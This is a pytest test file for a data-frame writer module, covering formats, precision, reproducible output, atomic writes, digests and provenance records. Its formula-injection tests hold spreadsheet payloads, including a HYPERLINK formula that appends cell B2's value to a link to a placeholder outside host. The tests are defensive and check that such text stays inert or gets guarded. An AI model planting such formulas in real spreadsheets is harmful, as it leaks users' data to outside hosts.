"""This module tests :mod:`wrapkit.io`."""

from __future__ import annotations  # For postponed evaluation of annotations

import datetime as dt  # For the times written to JSON
import enum  # For a float with a name
import json  # For reading back the JSON output
from decimal import Decimal  # For the decimal numbers written to JSON
from typing import TYPE_CHECKING, Any  # For the type hints

import pandas as pd  # For the frames written and read back
import pytest  # For parametrize and raises

from wrapkit import (
    io,  # For the module under test
    provenance,  # For the records written beside a file
)

if TYPE_CHECKING:
    from pathlib import Path  # For the tmp_path type hints


@pytest.mark.parametrize(
    ("name", "fmt"),
    [
        ("a.xlsx", "excel"),
        ("a.XLS", "excel"),
        ("a.parquet", "parquet"),
        ("a.json", "json"),
        ("a.csv", "csv"),
        ("a.txt", "csv"),
    ],
)
def test_frame_format(name: str, fmt: str) -> None:
    """This function checks that the extension picks the format."""
    assert io.frame_format(name) == fmt


def _frame() -> pd.DataFrame:
    """
    This function returns a frame with a timezone-aware column.

    Returns:
        pd.DataFrame: Two rows.
    """
    return pd.DataFrame(
        {
            "date": pd.to_datetime(["2024-01-01", "2024-01-02"]).tz_localize("UTC"),
            "value": [1.0, 2.0],
        }
    )


def test_write_each_format(tmp_path: Path) -> None:
    """This function checks that every format round-trips the values."""
    frame = _frame()
    csv = io.write_frame(frame, tmp_path / "a.csv")
    assert pd.read_csv(csv)["value"].tolist() == [1.0, 2.0]
    xlsx = io.write_frame(frame, tmp_path / "a.xlsx")
    back = pd.read_excel(xlsx, sheet_name="data")
    assert back["value"].tolist() == [1.0, 2.0]
    assert frame["date"].dt.tz is not None  # input untouched
    parquet = io.write_frame(frame, str(tmp_path / "a.parquet"))
    assert pd.read_parquet(parquet)["value"].tolist() == [1.0, 2.0]
    js = io.write_frame(frame, tmp_path / "a.json")
    records = json.loads(js.read_text("utf-8"))
    assert records[0]["value"] == 1.0
    assert records[0]["date"].startswith("2024-01-01T00:00:00")


def test_excel_keeps_formula_text_inert(tmp_path: Path) -> None:
    """This function checks that text that starts with ``=`` is stored as text, in cells and headers."""
    import openpyxl  # For reading the cell types of the written workbook

    link = '=HYPERLINK("https://example.invalid/?q="&B2,"open")'
    frame = pd.DataFrame({"=1+1": [link, "plain"], "value": [1.5, 2.0]})
    path = io.write_frame(frame, tmp_path / "a.xlsx")
    sheet = openpyxl.load_workbook(path)["data"]
    cells = [cell for row in sheet.iter_rows() for cell in row]
    assert "f" not in {cell.data_type for cell in cells}
    assert sheet["A1"].value == "=1+1"
    assert sheet["A2"].value == link
    assert sheet["B2"].data_type == "n"
    back = pd.read_excel(path, sheet_name="data")
    assert back["=1+1"].tolist() == [link, "plain"]
    assert back["value"].tolist() == [1.5, 2.0]


def test_write_explicit_format(tmp_path: Path) -> None:
    """This function checks that an explicit format overrides the extension."""
    path = io.write_frame(_frame(), tmp_path / "a.dat", "json")
    assert json.loads(path.read_text("utf-8"))[1]["value"] == 2.0


@pytest.mark.parametrize("name", ["a.xls", "A.XLS"])
def test_write_frame_refuses_xls(tmp_path: Path, name: str) -> None:
    """This function checks that Excel output to a ``.xls`` name is refused, and nothing is written."""
    with pytest.raises(ValueError, match=r"\.xlsx"):
        io.write_frame(pd.DataFrame({"a": [1]}), tmp_path / name)
    assert not (tmp_path / name).exists()


def _mixed() -> pd.DataFrame:
    """
    This function returns a frame of text, integers, floats with a gap, dates and datetimes.

    Returns:
        pd.DataFrame: Three rows, one value with a comma and one with a
        newline, a midnight in the datetime column.
    """
    return pd.DataFrame(
        {
            "name": ["São Tomé", "a,b", "line\nbreak"],
            "count": [1, 2, 300],
            "value": [1.5, float("nan"), 110.0],
            "date": pd.to_datetime(["2024-01-01", "2024-02-01", "2024-03-01"]),
            "time": pd.to_datetime(
                ["2024-01-01 00:00", "2024-01-01 13:30", "2024-01-02 01:00:05"],
                format="ISO8601",
            ),
        }
    )


@pytest.mark.parametrize("name", ["a.csv", "a.json"])
def test_text_output_is_utf8_with_lf(tmp_path: Path, name: str) -> None:
    r"""This function checks that CSV and JSON end lines with ``\n`` on every OS."""
    raw = io.write_frame(_mixed(), tmp_path / name).read_bytes()
    assert b"\n" in raw
    assert b"\r\n" not in raw
    raw.decode("utf-8")


FORMULAS = pd.DataFrame(
    {
        "name": ['=HYPERLINK("https://x.test/","x")', "plain", "@SUM(A1)", None],
        "=total": [1, 2, 3, 4],
        "note": ["-1.5", "--", "+351 21", "\tTAB"],
        "value": [-1.0, 2.0, 3.0, 4.0],
    }
)


def test_csv_warns_about_formula_text_and_keeps_it(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    """This function checks that formula-like text is written as sent, with a warning naming its columns."""
    path = tmp_path / "out.csv"
    with caplog.at_level("WARNING", logger="wrapkit.io"):
        io.write_frame(FORMULAS, path)
    (message,) = [r.getMessage() for r in caplog.records]
    assert message.startswith("Columns name, =total, note of out.csv hold text")
    assert "formula_guard=True" in message
    back = pd.read_csv(path)
    assert list(back.columns) == list(FORMULAS.columns)
    assert back["name"].iloc[0] == FORMULAS["name"].iloc[0]
    assert io.frame_digest(back) == io.frame_digest(FORMULAS)
    caplog.clear()
    with caplog.at_level("WARNING", logger="wrapkit.io"):
        io.write_frame(pd.DataFrame({"x": ["-1.5", "--", "a"], "y": [-1, 2, 3]}), path)
        io.write_frame(FORMULAS, tmp_path / "out.xlsx")
        io.write_frame(FORMULAS, tmp_path / "out.json")
    assert caplog.records == []


@pytest.mark.parametrize("dtype", ["str", "object"])
@pytest.mark.parametrize("guard", [False, True])
def test_csv_of_an_empty_table(tmp_path: Path, dtype: str, *, guard: bool) -> None:
    """This function checks that a table with a text column and no rows is written, header only."""
    empty = pd.DataFrame({"name": pd.Series([], dtype=dtype), "=v": []})
    path = tmp_path / "empty.csv"
    io.write_frame(empty, path, formula_guard=guard)
    header = "name,'=v" if guard else "name,=v"
    assert path.read_text(encoding="utf-8-sig").splitlines() == [header]


def test_csv_formula_guard(tmp_path: Path, caplog: pytest.LogCaptureFixture) -> None:
    """This function checks that formula_guard prefixes ' to formula-like text and headers, and leaves the frame alone."""
    before = FORMULAS.copy()
    path = tmp_path / "out.csv"
    with caplog.at_level("WARNING", logger="wrapkit.io"):
        io.write_frame(FORMULAS, path, formula_guard=True, record=True)
    assert caplog.records == []
    pd.testing.assert_frame_equal(FORMULAS, before)
    lines = path.read_text(encoding="utf-8").splitlines()
    assert lines[0] == "name,'=total,note,value"
    assert lines[1].startswith("\"'=HYPERLINK(")
    assert lines[3] == "'@SUM(A1),3,'+351 21,3.0"
    assert lines[2] == "plain,2,--,2.0"
    back = pd.read_csv(path)
    assert back["note"].tolist() == ["-1.5", "--", "'+351 21", "'\tTAB"]
    strings = pd.DataFrame({"s": pd.array(["=x", "y"], dtype="string")})
    io.write_frame(strings, path, formula_guard=True)
    assert path.read_text(encoding="utf-8") == "s\n'=x\ny\n"


# Numbers that 10 decimals do not hold.
LONG = [
    3.3e-11,
    1e-15,
    1.23456789012e-07,
    0.123456789012345,
    -1 / 3,
    100 / 3,
    5e-324,
    1.2345678901e20,
]


def _json_cells(column: object, tmp_path: Path) -> list[Any]:
    """
    This function writes one column to JSON and returns its cells as ``json.loads`` reads them.

    Args:
        column (object): The cells.
        tmp_path (Path): The folder of the file.

    Returns:
        list[Any]: The cells.
    """
    path = io.write_frame(pd.DataFrame({"a": column}), tmp_path / "a.json")
    return [record["a"] for record in json.loads(path.read_text("utf-8"))]


def _pandas_json(frame: pd.DataFrame) -> str:
    """
    This function returns the JSON text pandas gives a frame, the reference for the layout.

    Args:
        frame (pd.DataFrame): The data.

    Returns:
        str: The text.
    """
    return frame.to_json(orient="records", date_format="iso", indent=2)


@pytest.mark.parametrize(
    "dtype", ["float64", "Float64", "double[pyarrow]", "object", "category"]
)
def test_json_keeps_every_digit(tmp_path: Path, dtype: str) -> None:
    """This function checks that a number in JSON reads back as the same float, and a missing one as null."""
    assert _json_cells(pd.Series([*LONG, None], dtype=dtype), tmp_path) == [*LONG, None]


def test_json_writes_numbers_that_are_not_finite_as_null(tmp_path: Path) -> None:
    """This function checks NaN and the infinities next to a number that needs all its digits."""
    values = [float("nan"), float("inf"), -float("inf"), 1 / 3]
    expected = [None, None, None, 1 / 3]
    assert _json_cells(values, tmp_path) == expected
    assert _json_cells([values], tmp_path) == [expected]


def test_json_keeps_every_digit_inside_a_cell(tmp_path: Path) -> None:
    """This function checks numbers in lists, mappings, arrays and intervals."""
    array = pd.Series([1 / 3, 0.5]).to_numpy()
    cells = [
        [1 / 3, "x", None, (0.5, {"k": [1 / 7]})],
        {"a": 1 / 3, "b": {1: 3.3e-11}},
        array,
        pd.Series([array, array.astype("float32")]).to_numpy(),
        {1 / 3},
        complex(1 / 3, 1),
        "0.3333333333333333",
    ]
    assert _json_cells(pd.Series(cells, dtype=object), tmp_path) == [
        [1 / 3, "x", None, [0.5, {"k": [1 / 7]}]],
        {"a": 1 / 3, "b": {"1": 3.3e-11}},
        [1 / 3, 0.5],
        [[1 / 3, 0.5], [0.3333333433, 0.5]],
        [1 / 3],
        {"imag": 1.0, "real": 1 / 3},
        "0.3333333333333333",
    ]
    (cut,) = _json_cells(pd.arrays.IntervalArray.from_tuples([(0, 1 / 3)]), tmp_path)
    assert (cut["left"], cut["right"], cut["closed"]) == (0.0, 1 / 3, "right")


@pytest.mark.parametrize("dtype", ["float32", "Float32", "float[pyarrow]"])
def test_json_float32_reads_back_as_float32(tmp_path: Path, dtype: str) -> None:
    """This function checks that a float32 number has the digits a float32 needs, no more."""
    column = pd.Series([0.1, 3.3e-11, 16777216.0, 1.2345678e-05], dtype=dtype)
    path = io.write_frame(pd.DataFrame({"a": column}), tmp_path / "a.json")
    texts = [line[8:] for line in path.read_text("utf-8").split("\n") if ":" in line]
    assert texts == ["0.1000000015", "3.3e-11", "16777216.0", "1.2345678e-05"]
    back = pd.Series(_json_cells(column, tmp_path), dtype="float32")
    assert back.tolist() == column.astype("float32").tolist()


@pytest.mark.parametrize("dtype", ["object", "decimal128(20, 15)[pyarrow]"])
def test_json_keeps_decimals(tmp_path: Path, dtype: str) -> None:
    """This function checks Decimal numbers, which pandas 2 writes as numbers and pandas 3 as text."""
    import pyarrow as pa  # For the decimal type of an Arrow column

    numbers = [Decimal("0.100000000000000"), Decimal("0.123456789012345")]
    arrow = pd.ArrowDtype(pa.decimal128(20, 15))
    column = pd.Series(numbers, dtype=dtype if dtype == "object" else arrow)
    cells = _json_cells(column, tmp_path)
    assert [float(cell) for cell in cells] == [0.1, 0.123456789012345]
    kept = pd.DataFrame({"a": column.iloc[:1]})
    path = io.write_frame(kept, tmp_path / "b.json")
    assert path.read_text("utf-8") == _pandas_json(kept)


def test_json_decimals_get_no_digits_of_a_float(tmp_path: Path) -> None:
    """This function checks Decimal numbers that no float holds, which pandas 2 writes as the nearest float."""
    texts = ["588108565953.135", "89352182972487.7", "1234567890123456.78", "0.1"]
    frame = pd.DataFrame({"a": pd.Series([Decimal(t) for t in texts], dtype=object)})
    path = io.write_frame(frame, tmp_path / "a.json")
    records = json.loads(path.read_text("utf-8"), parse_float=Decimal)
    assert [Decimal(record["a"]) for record in records] == [Decimal(t) for t in texts]


def test_json_of_a_float_that_prints_itself_in_another_way(tmp_path: Path) -> None:
    """This function checks subclasses of ``float`` with their own text, which is no number in JSON."""

    class Share(float):
        """This class prints a share in percent."""

        def __str__(self) -> str:
            """This function returns the share in percent."""
            return f"{float(self):.1%}"

    class Level(float, enum.Enum):
        """This class names a number that needs all its digits."""

        LOW = 1 / 3

    cells = pd.Series([Share(1 / 3), Level.LOW], dtype=object)
    assert _json_cells(cells, tmp_path) == [1 / 3, 1 / 3]


def test_json_keeps_times_finer_than_a_millisecond(tmp_path: Path) -> None:
    """This function checks that a time has the digits it needs: three, six or nine."""
    texts = ["2024-07-01 12:00", "2024-07-01 12:00:00.5", "2024-07-01 12:00:00.123456"]
    texts += ["1969-12-31 23:59:59.999999999", "NaT"]
    times = pd.Series(pd.to_datetime(texts, format="ISO8601"))
    expected = [
        "2024-07-01T12:00:00.000",
        "2024-07-01T12:00:00.500",
        "2024-07-01T12:00:00.123456",
        "1969-12-31T23:59:59.999999999",
        None,
    ]
    assert _json_cells(times, tmp_path) == expected
    assert _json_cells(times.astype(object), tmp_path) == expected
    assert _json_cells([[times[2], times.to_numpy()]], tmp_path) == [
        [expected[2], expected]
    ]
    zoned = times.dt.tz_localize("UTC").dt.tz_convert("Europe/Lisbon")
    utc = [text and f"{text}Z" for text in expected]
    assert _json_cells(zoned, tmp_path) == utc
    assert _json_cells(zoned.astype(object), tmp_path) == utc
    back = pd.Series(pd.to_datetime(pd.Series(utc)))
    assert back.dropna().tolist() == zoned.dropna().tolist()


def test_json_keeps_column_labels_that_are_times(tmp_path: Path) -> None:
    """This function checks a label with microseconds, next to one without and to other labels."""
    fine = pd.Timestamp("2024-01-01 00:00:00.000001")
    frame = pd.DataFrame([[1, 2, 3, 4]], columns=[fine, dt.date(2024, 1, 2), 1 / 3, 5])
    path = io.write_frame(frame, tmp_path / "a.json")
    assert list(json.loads(path.read_text("utf-8"))[0].items()) == [
        ("2024-01-01T00:00:00.000001", 1),
        ("2024-01-02T00:00:00.000", 2),
        ("0.3333333333333333", 3),
        ("5", 4),
    ]


def _unchanged() -> pd.DataFrame:
    """
    This function returns a frame of many types that pandas writes to JSON without losing anything.

    Returns:
        pd.DataFrame: Three rows, an index that repeats and labels that are
        not all text.
    """
    numbers = [0.1, 1234567.89, 306428.3505424645]
    frame = pd.DataFrame(
        {
            "a/é": ["x/y", 'quote "', None],
            1: numbers,
            2.5: pd.array([1e20, None, 1e-7], dtype="Float64"),
            "small": pd.array([0.1, 1e-9, 2.5], dtype="float32"),
            "int": pd.array([2**62, None, 1], dtype="Int64"),
            "big": [2**64, 1, True],
            "flag": [True, False, True],
            "cat": pd.Categorical(["b", None, "a"]),
            "time": pd.to_datetime(
                ["2024-01-01", "NaT", "2024-01-01 00:00:00.5"], format="ISO8601"
            ),
            "span": pd.to_timedelta([1, 1500, None], unit="us"),
            "cell": [[0.5, {"k": (1, None)}, []], {}, dt.time(1, 2, 3, 4)],
            "day": [dt.date(2024, 1, 1), None, b"bytes"],
        },
        index=[7, 7, 8],
    )
    zoned = pd.to_datetime(["2024-07-01", "NaT", "2024-07-02"]).tz_localize("UTC")
    return frame.assign(zoned=zoned.tz_convert("Europe/Lisbon"))


def test_json_bytes_are_those_of_pandas(tmp_path: Path) -> None:
    """This function checks that data pandas writes exactly gives the bytes pandas gives it."""
    many = _unchanged()
    limits = pd.DataFrame({"a": [-0.0, 1e15, 1e16, 9e-16, 1.7e300]})
    for frame in (many, many.iloc[:0], many[[]], pd.DataFrame(), limits):
        before = frame.copy()
        path = io.write_frame(frame, tmp_path / "a.json")
        assert path.read_bytes() == _pandas_json(frame).encode("ascii")
        pd.testing.assert_frame_equal(frame, before)


def test_json_changes_only_the_cells_that_lost_digits(tmp_path: Path) -> None:
    """This function checks the text around a number and a time that need more digits."""
    frame = _unchanged()
    before = _pandas_json(frame)
    frame.isetitem(1, [0.1, 1234567.89, 1 / 3])
    frame.isetitem(8, [*frame["time"][:2], pd.Timestamp("2024-01-01 00:00:00.000001")])
    copy = frame.copy()
    path = io.write_frame(frame, tmp_path / "a.json")
    expected = before.replace("306428.3505424645", "0.3333333333333333")
    expected = expected.replace("T00:00:00.500", "T00:00:00.000001")
    assert path.read_text("utf-8") == expected
    pd.testing.assert_frame_equal(frame, copy)


def test_json_file_holds_the_data_its_record_names(tmp_path: Path) -> None:
    """This function checks that the digest in the record is that of the data read back from the JSON file."""
    fine = pd.to_datetime(["2024-01-01T00:00:00.000", "2024-01-01T00:00:00.123456"])
    frame = pd.DataFrame(
        {"share": [3.3e-11, 0.123456789012345], "time": fine, "count": [1, 2]}
    ).assign(zoned=fine.tz_localize("Europe/Lisbon"))
    path = io.write_frame(frame, tmp_path / "a.json", record=[])
    digest = provenance.read_record(path).data_sha256
    assert digest == io.frame_digest(frame)
    text = path.read_text("utf-8")
    for back in (
        pd.DataFrame(json.loads(text)),
        pd.read_json(path, precise_float=True, convert_dates=False),
    ):
        parsed = back.assign(
            time=pd.to_datetime(back["time"]), zoned=pd.to_datetime(back["zoned"])
        )
        assert io.frame_digest(parsed) == digest


@pytest.mark.parametrize("value", [0.5, 1 / 3])
def test_json_keeps_the_compression_of_its_name(tmp_path: Path, value: float) -> None:
    """This function checks a ``.gz`` name: one member named after the file, no time of writing."""
    import gzip  # For decompressing the output

    frame = pd.DataFrame({"a": [value]})
    raw = io.write_frame(frame, tmp_path / "a.json.gz", "json").read_bytes()
    assert raw[4:8] == b"\0\0\0\0"  # the gzip header's MTIME field
    assert b"a.json\0" in raw[:32]
    plain = io.write_frame(frame, tmp_path / "a.dat", "json").read_bytes()
    assert gzip.decompress(raw) == plain
    assert json.loads(plain) == [{"a": value}]


def test_json_refuses_duplicate_columns(tmp_path: Path) -> None:
    """This function checks that two columns of one name are refused as pandas refuses them."""
    frame = pd.DataFrame([[1 / 3, 0.5]], columns=["a", "a"])
    with pytest.raises(ValueError, match="columns must be unique for orient='records'"):
        io.write_frame(frame, tmp_path / "a.json")
    assert list(tmp_path.iterdir()) == []


def test_csv_is_utf8(tmp_path: Path) -> None:
    """This function checks that CSV text is UTF-8, whatever the locale."""
    raw = io.write_frame(_mixed(), tmp_path / "a.csv").read_bytes()
    assert "São Tomé".encode() in raw
    assert raw.startswith(b"name,count,value,date,time\n")


def test_gzip_csv_is_reproducible(tmp_path: Path) -> None:
    """This function checks that a ``.gz`` CSV has a zero gzip timestamp and names the destination."""
    import gzip  # For decompressing the output

    path = io.write_frame(_mixed(), tmp_path / "a.csv.gz")
    raw = path.read_bytes()
    assert raw[4:8] == b"\0\0\0\0"  # the gzip header's MTIME field
    assert b"a.csv\0" in raw[:32]  # the original file name, not a temporary one
    assert b"\r\n" not in gzip.decompress(raw)
    assert pd.read_csv(path)["count"].tolist() == [1, 2, 300]


def _move_clock(monkeypatch: pytest.MonkeyPatch) -> None:
    """
    This function moves the clocks openpyxl and zipfile read to 2031.

    Args:
        monkeypatch (pytest.MonkeyPatch): Undoes the patch after the test.
    """
    import datetime as dt  # For the fake clock
    import time  # For the local-time conversion zipfile uses
    import types  # For the stand-in datetime and time modules
    import zipfile  # For its clock

    import openpyxl.packaging.core  # For the clock of the created time
    import openpyxl.writer.excel  # For the clock of the modified time

    class _Later(dt.datetime):
        """This class is a datetime whose ``now`` is in 2031."""

        @classmethod
        def now(cls, tz: dt.tzinfo | None = None) -> _Later:
            """
            This method returns a fixed instant in 2031.

            Args:
                tz (dt.tzinfo | None): The time zone.

            Returns:
                _Later: 2031-05-06 07:08:09.
            """
            return cls(2031, 5, 6, 7, 8, 9, tzinfo=tz)

    fake_datetime = types.SimpleNamespace(datetime=_Later, timezone=dt.timezone)
    monkeypatch.setattr(openpyxl.packaging.core, "datetime", fake_datetime)
    monkeypatch.setattr(openpyxl.writer.excel, "datetime", fake_datetime)
    fake_time = types.SimpleNamespace(time=lambda: 1.94e9, localtime=time.localtime)
    monkeypatch.setattr(zipfile, "time", fake_time)


def _plain_xlsx(frame: pd.DataFrame) -> bytes:
    """
    This function returns the workbook pandas and openpyxl write on their own.

    Args:
        frame (pd.DataFrame): The data.

    Returns:
        bytes: The .xlsx file.
    """
    from io import BytesIO  # For writing in memory

    buffer = BytesIO()
    with pd.ExcelWriter(buffer, engine="openpyxl") as writer:
        frame.to_excel(writer, index=False)
    return buffer.getvalue()


def test_excel_is_byte_identical_across_runs(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """This function checks that the same frame gives the same .xlsx bytes at another time."""
    import openpyxl  # For reading the document properties

    frame = _mixed().assign(zoned=_frame()["date"].reindex(range(3)))
    first = io.write_frame(frame, tmp_path / "a.xlsx").read_bytes()
    plain = _plain_xlsx(_mixed())
    _move_clock(monkeypatch)
    # The new clock reaches openpyxl and zipfile: their own output changes.
    assert _plain_xlsx(_mixed()) != plain
    path = io.write_frame(frame, tmp_path / "b.xlsx")
    assert path.read_bytes() == first
    props = openpyxl.load_workbook(path).properties
    assert str(props.created) == str(props.modified) == "2000-01-01 00:00:00"
    assert props.lastModifiedBy is None
    back = pd.read_excel(path, sheet_name="data")
    pd.testing.assert_frame_equal(back, pd.read_excel(tmp_path / "a.xlsx"))
    assert back["name"].tolist() == frame["name"].tolist()
    assert back["time"].tolist() == frame["time"].tolist()
    assert back["zoned"].tolist()[:2] == [
        pd.Timestamp("2024-01-01"),
        pd.Timestamp("2024-01-02"),
    ]


def test_excel_archive_is_normalised(tmp_path: Path) -> None:
    """This function checks the order, timestamps and attributes of the .xlsx members."""
    import zipfile  # For reading the archive

    path = io.write_frame(_mixed(), tmp_path / "a.xlsx")
    with zipfile.ZipFile(path) as archive:
        infos = archive.infolist()
        assert archive.testzip() is None
    names = [info.filename for info in infos]
    assert names == sorted(names)
    assert names[0] == "[Content_Types].xml"
    assert {info.date_time for info in infos} == {(1980, 1, 1, 0, 0, 0)}
    assert {info.compress_type for info in infos} == {zipfile.ZIP_DEFLATED}
    assert {info.create_system for info in infos} == {3}


def test_parquet_is_byte_identical(tmp_path: Path) -> None:
    """This function checks that two Parquet writes of a frame match, and record the pyarrow version."""
    import pyarrow as pa  # For the installed version
    import pyarrow.parquet as pq  # For the file metadata

    frame = _mixed().assign(zoned=_frame()["date"].reindex(range(3)))
    first = io.write_frame(frame, tmp_path / "a.parquet").read_bytes()
    second = io.write_frame(frame, tmp_path / "b.parquet").read_bytes()
    assert first == second
    created_by = pq.ParquetFile(tmp_path / "a.parquet").metadata.created_by
    assert pa.__version__ in created_by


@pytest.mark.parametrize("name", ["a.csv", "a.json", "a.parquet", "a.xlsx"])
def test_failed_write_keeps_existing_file(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, name: str
) -> None:
    """This function checks that a write that fails halfway leaves the old file and no temporary file."""
    kind = io.frame_format(name)

    def broken(frame: pd.DataFrame, path: Path) -> None:
        path.write_text("half a dataset", "utf-8")
        msg = "disk full"
        raise OSError(msg)

    monkeypatch.setitem(io._WRITERS, kind, broken)
    path = tmp_path / name
    path.write_text("old", "utf-8")
    with pytest.raises(OSError, match="disk full"):
        io.write_frame(_mixed(), path)
    assert path.read_text("utf-8") == "old"
    assert [p.name for p in tmp_path.iterdir()] == [name]


def test_failed_write_creates_nothing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """This function checks that a failing pandas writer leaves no file when there was none."""

    def broken(*args: object, **kwargs: object) -> None:
        msg = "interrupted"
        raise KeyboardInterrupt(msg)

    monkeypatch.setattr(pd.DataFrame, "to_csv", broken)
    with pytest.raises(KeyboardInterrupt):
        io.write_frame(_mixed(), tmp_path / "a.csv")
    assert list(tmp_path.iterdir()) == []


def test_write_replaces_existing_file(tmp_path: Path) -> None:
    """This function checks that a write replaces an existing file and leaves only it."""
    path = tmp_path / "a.csv"
    path.write_text("old", "utf-8")
    io.write_frame(_mixed(), path)
    assert pd.read_csv(path)["count"].tolist() == [1, 2, 300]
    assert [p.name for p in tmp_path.iterdir()] == ["a.csv"]


def test_frame_digest_ignores_row_and_column_order() -> None:
    """This function checks that shuffling rows, columns and the index keeps the digest."""
    frame = _mixed()
    shuffled = frame.iloc[[2, 0, 1], [3, 1, 4, 0, 2]].set_axis([7, 8, 9])
    assert io.frame_digest(shuffled) == io.frame_digest(frame)


def test_frame_digest_survives_csv_round_trip(tmp_path: Path) -> None:
    """This function checks that a frame and the CSV read back from it have the same digest."""
    frame = _mixed()
    back = pd.read_csv(io.write_frame(frame, tmp_path / "a.csv"))
    assert back["date"].dtype != frame["date"].dtype  # the dates came back as text
    assert io.frame_digest(back) == io.frame_digest(frame)
    parsed = pd.read_csv(tmp_path / "a.csv", parse_dates=["date", "time"])
    assert io.frame_digest(parsed) == io.frame_digest(frame)


def test_frame_digest_survives_parquet_round_trip(tmp_path: Path) -> None:
    """This function checks that a frame and the Parquet read back from it have the same digest."""
    frame = _mixed().assign(zoned=_frame()["date"].reindex(range(3)))
    frame["count"] = frame["count"].astype("Int64")
    frame["name"] = frame["name"].astype("string")
    back = pd.read_parquet(io.write_frame(frame, tmp_path / "a.parquet"))
    assert io.frame_digest(back) == io.frame_digest(frame)


def test_frame_digest_ignores_int_float_flip() -> None:
    """This function checks that ``110`` and ``110.0`` give the same digest."""
    assert io.frame_digest(pd.DataFrame({"a": [110, 2]})) == io.frame_digest(
        pd.DataFrame({"a": [110.0, 2.0]})
    )


def test_frame_digest_changes_with_a_value() -> None:
    """This function checks that changing one value, or a column name, changes the digest."""
    frame = _mixed()
    changed = frame.copy()
    changed.loc[1, "value"] = 2.5
    renamed = frame.rename(columns={"value": "values"})
    digests = {io.frame_digest(f) for f in (frame, changed, renamed)}
    assert len(digests) == 3


def test_frame_digest_canonical_form() -> None:
    """This function pins the canonical text :func:`wrapkit.io.frame_digest` hashes."""
    import hashlib  # For the expected digest

    frame = pd.DataFrame(
        {
            "b": [True, None, False],
            "a": [1e20, 0.1, -0.0],
            "c": pd.to_datetime(
                ["2024-01-01 00:00", "2024-07-01 12:00:00.5", "NaT"], format="ISO8601"
            ).tz_localize("Europe/Lisbon"),
            "d": pd.to_datetime(["2024-01-01", "NaT", "2024-01-03"]),
            "e": ["x", pd.NA, '"q",\n'],
            "f": [float("inf"), 3, pd.Timestamp("2024-01-01 00:00:00.000000001")],
        }
    )
    lines = [
        '["a","b","c","d","e","f"]',
        '["100000000000000000000","true","2024-01-01 00:00:00+00:00","2024-01-01","x","inf"]',
        '["0.1","","2024-07-01 11:00:00.500000+00:00","","","3"]',
        '["0","false","","2024-01-03","\\"q\\",\\n","2024-01-01 00:00:00.000000001"]',
    ]
    text = "\n".join([lines[0], *sorted(lines[1:])])
    expected = hashlib.sha256(text.encode("utf-8")).hexdigest()
    assert io.frame_digest(frame) == expected


def test_frame_digest_other_values() -> None:
    """This function checks the text of values that are neither numbers nor timestamps."""
    import hashlib  # For the expected digest

    frame = pd.DataFrame({"a": [[1, 2], "é"]})
    text = '["a"]\n["[1, 2]"]\n["\\u00e9"]'
    assert io.frame_digest(frame) == hashlib.sha256(text.encode()).hexdigest()
    empty = pd.DataFrame(columns=["b", "a"])
    expected = hashlib.sha256(b'["a","b"]').hexdigest()
    assert io.frame_digest(empty) == expected


def test_frame_digest_refuses_duplicate_columns() -> None:
    """This function checks that duplicate column names are refused."""
    frame = pd.DataFrame([[1, 2]], columns=["a", "a"])
    with pytest.raises(ValueError, match="unique column names"):
        io.frame_digest(frame)


def _item(content: bytes) -> provenance.Retrieval:
    """
    This function builds a retrieval of one answer.

    Args:
        content (bytes): The answer's body.

    Returns:
        provenance.Retrieval: The record.
    """
    return provenance.retrieval(
        "GET",
        "https://api.example.org/v1/x",
        [("code", "A")],
        status=200,
        headers={},
        content=content,
        retrieved_at="2026-12-19T10:00:00Z",
    )


def test_write_frame_record_from_attached_retrievals(tmp_path: Path) -> None:
    """This function checks record=True: the record holds the frame's retrievals, hashes and shape."""
    frame = pd.DataFrame({"date": ["2024-01-01"], "value": [1.5]})
    provenance.attach(frame, [_item(b"a")])
    path = io.write_frame(frame, tmp_path / "d.csv", record=True)
    saved = provenance.read_record(path)
    assert saved.retrievals == (_item(b"a"),)
    assert saved.data_sha256 == io.frame_digest(frame)
    assert saved.rows == 1
    assert saved.columns == {"date": str(frame["date"].dtype), "value": "float64"}
    assert saved.file == "d.csv"


def test_write_frame_record_from_given_retrievals(tmp_path: Path) -> None:
    """This function checks a record built from retrievals the caller passes."""
    frame = pd.DataFrame({"value": [1]})
    path = io.write_frame(frame, tmp_path / "d.parquet", record=iter([_item(b"b")]))
    assert provenance.read_record(path).retrievals == (_item(b"b"),)


def test_write_frame_without_record_writes_no_record(tmp_path: Path) -> None:
    """This function checks that the record file is written only on request."""
    path = io.write_frame(pd.DataFrame({"value": [1]}), tmp_path / "d.csv")
    assert not provenance.record_path(path).exists()


def test_write_frame_record_refused_before_writing(tmp_path: Path) -> None:
    """This function checks that a frame the record refuses leaves no data file."""
    frame = pd.DataFrame([[1, 2]], columns=["a", "a"])
    with pytest.raises(ValueError, match="unique column names"):
        io.write_frame(frame, tmp_path / "d.csv", record=True)
    assert list(tmp_path.iterdir()) == []


@pytest.mark.parametrize("name", ["d.csv", "d.xlsx", "d.parquet", "d.json"])
def test_write_frame_missing_folder_gives_pandas_message(
    tmp_path: Path, name: str
) -> None:
    """This function checks the missing-folder error wrappers show their users."""
    target = tmp_path / "nodir" / name
    with pytest.raises(
        OSError, match=r"^Cannot save file into a non-existent directory: '"
    ) as caught:
        io.write_frame(pd.DataFrame({"value": [1]}), target)
    assert str(target.parent) in str(caught.value)
    assert list(tmp_path.iterdir()) == []
